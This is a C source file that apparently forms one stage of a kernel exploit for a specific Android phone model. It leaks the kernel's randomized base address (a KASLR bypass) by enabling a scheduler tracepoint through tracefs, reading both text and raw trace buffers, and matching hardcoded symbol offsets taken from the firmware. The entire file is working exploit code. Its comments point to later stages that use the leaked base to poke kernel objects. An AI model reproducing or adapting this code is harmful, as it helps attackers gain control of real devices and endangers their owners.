#include "common.h"

/*
 * WLZ-AN00 KASLR leak
 */

#define SLIDE_TRACEFS_ROOT "/sys/kernel/tracing"

#define SLIDE_SAMPLE_USEC 250000
#define SLIDE_BUFFER_KB "4096"

struct slide_sym {
  const char *name;
  uint64_t link_off; /* symbol offset from KIMAGE_TEXT_BASE */
  uint32_t size;     /* symbol size, validates the table at runtime */
};

/* Verified against firmware/kernel_decomp.bin + kallsyms.txt:
 *   worker_thread   0x102910, next symbol 0x103270 → size 0x960
 *   rcu_gp_kthread  0x1e2974, next symbol 0x1e441c → size 0x1aa8
 * Both sizes were also echoed by the live trace text. */
static const struct slide_sym slide_syms[] = {
    {"worker_thread", 0x00102910ULL, 0x960},
    {"rcu_gp_kthread", 0x001e2974ULL, 0x1aa8},
};
#define SLIDE_NSYMS (sizeof(slide_syms) / sizeof(slide_syms[0]))

#define SLIDE_MAX_SITES 32
#define SLIDE_MAX_CALLERS 24

/* NOH port: the tracepoint id and the symbol sizes are per-build.  Read the id
 * from tracefs instead of trusting the WLZ constant. */
static uint16_t g_slide_event_id = SLIDE_TRACEFS_EVENT_ID;

static void slide_load_event_id(void) {
  int fd = open(SLIDE_TRACEFS_ROOT "/events/sched/sched_blocked_reason/id",
                O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  char buf[32];
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) {
    return;
  }
  buf[n] = 0;
  long v = strtol(buf, NULL, 10);
  if (v > 0 && v < 65536) {
    g_slide_event_id = (uint16_t)v;
    pr_info("slide: tracepoint id=%ld (built-in %d)\n", v, SLIDE_TRACEFS_EVENT_ID);
  }
}

struct slide_site {
  int sym;
  uint64_t site_off; /* link offset of the reported wchan */
  int count;
};

struct slide_caller {
  uint64_t addr;
  int count;
};

static int slide_tracefs_write(const char *path, const char *value) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  size_t len = strlen(value);
  ssize_t wrote = write(fd, value, len);
  close(fd);
  return wrote == (ssize_t)len;
}

/* ------------------------------------------------------------------ */
/* text trace: "<name>+0x<off>/0x<size>"                               */
/* ------------------------------------------------------------------ */

static long slide_parse_hex(const char **pp) {
  const char *p = *pp;
  long value = 0;
  int digits = 0;
  while (*p) {
    int d;
    if (*p >= '0' && *p <= '9') {
      d = *p - '0';
    } else if (*p >= 'a' && *p <= 'f') {
      d = *p - 'a' + 10;
    } else if (*p >= 'A' && *p <= 'F') {
      d = *p - 'A' + 10;
    } else {
      break;
    }
    value = value * 16 + d;
    p++;
    digits++;
  }
  *pp = p;
  return digits ? value : -1;
}

/* One text line, e.g.
 *   ... sched_blocked_reason: pid=505 iowait=0 caller=worker_thread+0x590/0x960
 *       [] delay=123 */
static void slide_parse_line(const char *line, struct slide_site *sites, int max_sites,
                             int *nsites) {
  const char *p = strstr(line, "caller=");
  if (!p) {
    return;
  }
  p += 7;

  for (size_t i = 0; i < SLIDE_NSYMS; i++) {
    size_t nlen = strlen(slide_syms[i].name);
    if (strncmp(p, slide_syms[i].name, nlen) != 0) {
      continue;
    }
    const char *q = p + nlen;
    if (q[0] != '+' || q[1] != '0' || q[2] != 'x') {
      return;
    }
    q += 3;
    long off = slide_parse_hex(&q);
    if (off < 0 || *q != '/') {
      return;
    }
    q++;
    if (q[0] != '0' || q[1] != 'x') {
      return;
    }
    q += 2;
    long size = slide_parse_hex(&q);
    if (size < 0) {
      return;
    }
    if ((uint32_t)size != slide_syms[i].size) {
      pr_warning("slide: %s size %#lx != image %#x — table mismatch\n",
                 slide_syms[i].name, size, slide_syms[i].size);
      return;
    }
    uint64_t site_off = slide_syms[i].link_off + (uint64_t)off;
    for (int k = 0; k < *nsites; k++) {
      if (sites[k].site_off == site_off) {
        sites[k].count++;
        return;
      }
    }
    if (*nsites < max_sites) {
      sites[*nsites].sym = (int)i;
      sites[*nsites].site_off = site_off;
      sites[*nsites].count = 1;
      (*nsites)++;
    }
    return;
  }
}

static int slide_collect_sites(struct slide_site *sites, int max_sites) {
  static char buf[262144];
  int nsites = 0;
  int fd = open(SLIDE_TRACEFS_ROOT "/trace", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  ssize_t n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) {
    return 0;
  }
  buf[n] = 0;

  char *line = buf;
  while (line && *line) {
    char *nl = strchr(line, '\n');
    if (nl) {
      *nl = 0;
    }
    slide_parse_line(line, sites, max_sites, &nsites);
    line = nl ? nl + 1 : NULL;
  }
  return nsites;
}

/* ------------------------------------------------------------------ */
/* raw trace: absolute callers                                         */
/* ------------------------------------------------------------------ */

static void slide_raw_counts(const unsigned char *page, size_t page_len,
                             struct slide_caller *out, int *nout) {
  if (page_len < 20) {
    return;
  }
  uint64_t commit = 0;
  memcpy(&commit, page + 8, sizeof(commit));
  size_t data_len = (size_t)(commit & 0xfffULL);
  size_t end = 16 + data_len;
  if (end > page_len) {
    end = page_len;
  }

  for (size_t pos = 16; pos + 4 <= end;) {
    uint32_t hdr = 0;
    memcpy(&hdr, page + pos, sizeof(hdr));
    uint32_t type_len = hdr & 0x1fU;
    if (type_len == 30) {
      pos += 8;
      continue;
    }
    if (type_len == 31) {
      pos += 12;
      continue;
    }
    if (type_len == 0 || type_len >= 29) {
      break;
    }
    size_t record_len = (size_t)type_len * 4;
    size_t record = pos + 4;
    if (record + record_len > end) {
      break;
    }
    uint16_t event_id = 0;
    memcpy(&event_id, page + record, sizeof(event_id));
    if (event_id == g_slide_event_id && record_len >= 24) {
      uint64_t caller = 0;
      memcpy(&caller, page + record + 16, sizeof(caller));
      if ((caller >> 48) == 0xffff) {
        int i;
        for (i = 0; i < *nout; i++) {
          if (out[i].addr == caller) {
            out[i].count++;
            break;
          }
        }
        if (i == *nout && *nout < SLIDE_MAX_CALLERS) {
          out[*nout].addr = caller;
          out[*nout].count = 1;
          (*nout)++;
        }
      }
    }
    pos = record + record_len;
  }
}

static int slide_collect_callers(struct slide_caller *out, int max) {
  int nout = 0;
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  (void)max;
  for (int cpu = 0; cpu < cpu_count; cpu++) {
    char path[128];
    snprintf(path, sizeof(path), SLIDE_TRACEFS_ROOT "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) {
      continue;
    }
    unsigned char page[4096];
    ssize_t got;
    while ((got = read(fd, page, sizeof(page))) > 0) {
      slide_raw_counts(page, (size_t)got, out, &nout);
    }
    close(fd);
  }
  return nout;
}

/* ------------------------------------------------------------------ */
/* resolve                                                             */
/* ------------------------------------------------------------------ */

static int slide_apply(uintptr_t base, const char *source) {
  kaslr_base = base;
  kaslr_slide = base - KIMAGE_TEXT_BASE;
  /* Linear-map randomness (memstart_offset_seed) is irrelevant here: every
   * image object we poke is addressed as kaslr_base + link offset. */
  slide_p0_offset = 0;
  kaslr_done = 1;
  pr_success("slide-kaslr-ok source=%s pid=%d base=%016llx slide=%016llx\n", source,
             getpid(), (unsigned long long)kaslr_base, (unsigned long long)kaslr_slide);
  return 1;
}

static int slide_leak_from_tracefs(void) {
  static const char tracing_on[] = SLIDE_TRACEFS_ROOT "/tracing_on";
  static const char trace[] = SLIDE_TRACEFS_ROOT "/trace";
  static const char buffer_kb[] = SLIDE_TRACEFS_ROOT "/buffer_size_kb";
  static const char event_enable[] =
      SLIDE_TRACEFS_ROOT "/events/sched/sched_blocked_reason/enable";

  /* Remember the ring size so the storm buffer can be handed back afterwards:
   * 4 MB x 8 CPUs of trace ring is a lot of kernel memory to keep pinned on a
   * phone that is already under load, and we only need it for one sample. */
  char kb_orig[32] = "1410";
  {
    int fd = open(buffer_kb, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
      ssize_t n = read(fd, kb_orig, sizeof(kb_orig) - 1);
      close(fd);
      if (n > 0) {
        kb_orig[n] = 0;
        char *nl = strpbrk(kb_orig, "\r\n");
        if (nl) {
          *nl = 0;
        }
      } else {
        snprintf(kb_orig, sizeof(kb_orig), "1410");
      }
    }
  }
  slide_load_event_id();
  slide_tracefs_write(buffer_kb, SLIDE_BUFFER_KB);
  if (!slide_tracefs_write(tracing_on, "0") || !slide_tracefs_write(event_enable, "1") ||
      !slide_tracefs_write(tracing_on, "1")) {
    pr_warning("slide tracefs setup failed errno=%d\n", errno);
    return 0;
  }
  int trace_fd = open(trace, O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (trace_fd >= 0) {
    close(trace_fd);
  }

  /* Let the kworker/rcu storm fill the ring with blocked_reason records. */
  usleep(SLIDE_SAMPLE_USEC);

  /* NOH port: freeze the ring FIRST, then read the text view and drain the raw
   * pipes.  Reading the text while tracing is still on lets new records overwrite
   * the ones we then drain, so the two views describe different event sets and
   * the (site, caller) vote scatters. */
  slide_tracefs_write(tracing_on, "0");
  slide_tracefs_write(event_enable, "0");

  struct slide_site sites[SLIDE_MAX_SITES];
  int nsites = slide_collect_sites(sites, SLIDE_MAX_SITES);

  struct slide_caller callers[SLIDE_MAX_CALLERS];
  int ncallers = slide_collect_callers(callers, SLIDE_MAX_CALLERS);

  /* Give the pinned ring memory back. */
  slide_tracefs_write(buffer_kb, kb_orig);

  pr_info("slide: %d site(s), %d caller(s)\n", nsites, ncallers);
  for (int i = 0; i < nsites; i++) {
    pr_info("slide site[%d] %s+%#llx count=%d\n", i, slide_syms[sites[i].sym].name,
            (unsigned long long)(sites[i].site_off - slide_syms[sites[i].sym].link_off),
            sites[i].count);
  }
  for (int i = 0; i < ncallers; i++) {
    pr_info("slide caller[%d] %016llx count=%d\n", i, (unsigned long long)callers[i].addr,
            callers[i].count);
  }

  if (!nsites || !ncallers) {
    pr_warning("slide: no samples\n");
    return 0;
  }

  /* Vote: every (site, caller) pair proposes base = caller - site_off,
   * weighted by the caller's observation count.  Only 512K-aligned in-range
   * candidates survive; a wrong pairing scatters over 512K buckets. */
  uintptr_t best_base = 0;
  int best_votes = 0;
  int best_support = 0;
  for (int s = 0; s < nsites; s++) {
    for (int c = 0; c < ncallers; c++) {
      if (callers[c].addr < sites[s].site_off) {
        continue;
      }
      uint64_t base = callers[c].addr - sites[s].site_off;
      if ((base & 0x7ffffULL) != 0) {
        continue;
      }
      if (base < 0xffffff8000000000ULL || base > 0xffffffff00000000ULL) {
        continue;
      }
      int votes = callers[c].count;
      int support = 1;
      for (int s2 = 0; s2 < nsites; s2++) {
        if (s2 == s) {
          continue;
        }
        for (int c2 = 0; c2 < ncallers; c2++) {
          if (callers[c2].addr == base + sites[s2].site_off) {
            votes += callers[c2].count;
            support++;
            break;
          }
        }
      }
      if (votes > best_votes) {
        best_votes = votes;
        best_base = (uintptr_t)base;
        best_support = support;
      }
    }
  }

  pr_info("slide: best base=%016llx votes=%d support=%d\n", (unsigned long long)best_base,
          best_votes, best_support);
  if (!best_base || best_votes < 3) {
    pr_warning("slide: no confident base\n");
    return 0;
  }
  return slide_apply(best_base, "blocked_reason");
}

int slide_leak_kernel_base(void) {
  const char *forced_base = getenv("SLIDE_BASE");
  if (forced_base && *forced_base) {
    errno = 0;
    char *end = NULL;
    unsigned long long value = strtoull(forced_base, &end, 0);
    if (!errno && end != forced_base && !*end) {
      return slide_apply((uintptr_t)value, "forced");
    }
    pr_warning("slide invalid forced base=%s\n", forced_base);
    return 0;
  }
  return slide_leak_from_tracefs();
}
